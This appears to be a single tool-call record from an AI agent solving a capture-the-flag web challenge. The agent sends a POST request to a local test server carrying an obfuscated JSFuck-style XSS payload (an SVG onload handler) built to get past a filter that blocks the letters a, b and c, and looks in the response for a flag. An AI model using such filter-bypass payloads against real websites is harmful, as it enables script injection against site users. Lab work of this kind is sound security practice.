# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用纯符号eval构造不含a/b/c的XSS payload绕过过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证纯符号eval payload是否消除Sorry提示并触发XSS或返回flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"Sorry","method":"POST","post-params":"name=\u003csvg/onload=([]+[])[([][[]]+[])[+[]]+([![]]+[])[+[]]+([![]]+[])[+!+[]]+([][[]]+[])[+!+[]]](([][[]]+[])[+!+[]]+(![]+[])[+!+[]]+(![]+[])[+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][[]]+[])[+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+(!![]+[])[+!+[]+!+[]])('XSS')\u003e","redirect-times":3,"regexp-match":"(?i)(flag|\\{[a-z0-9_-]+\\})","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"用纯符号eval构造不含a/b/c的XSS payload绕过过滤","identifier":"xss_no_abc_eval_bypass","next_movements":[{"id":"jsfuck_no_abc_payload","op":"doing"}]}
```

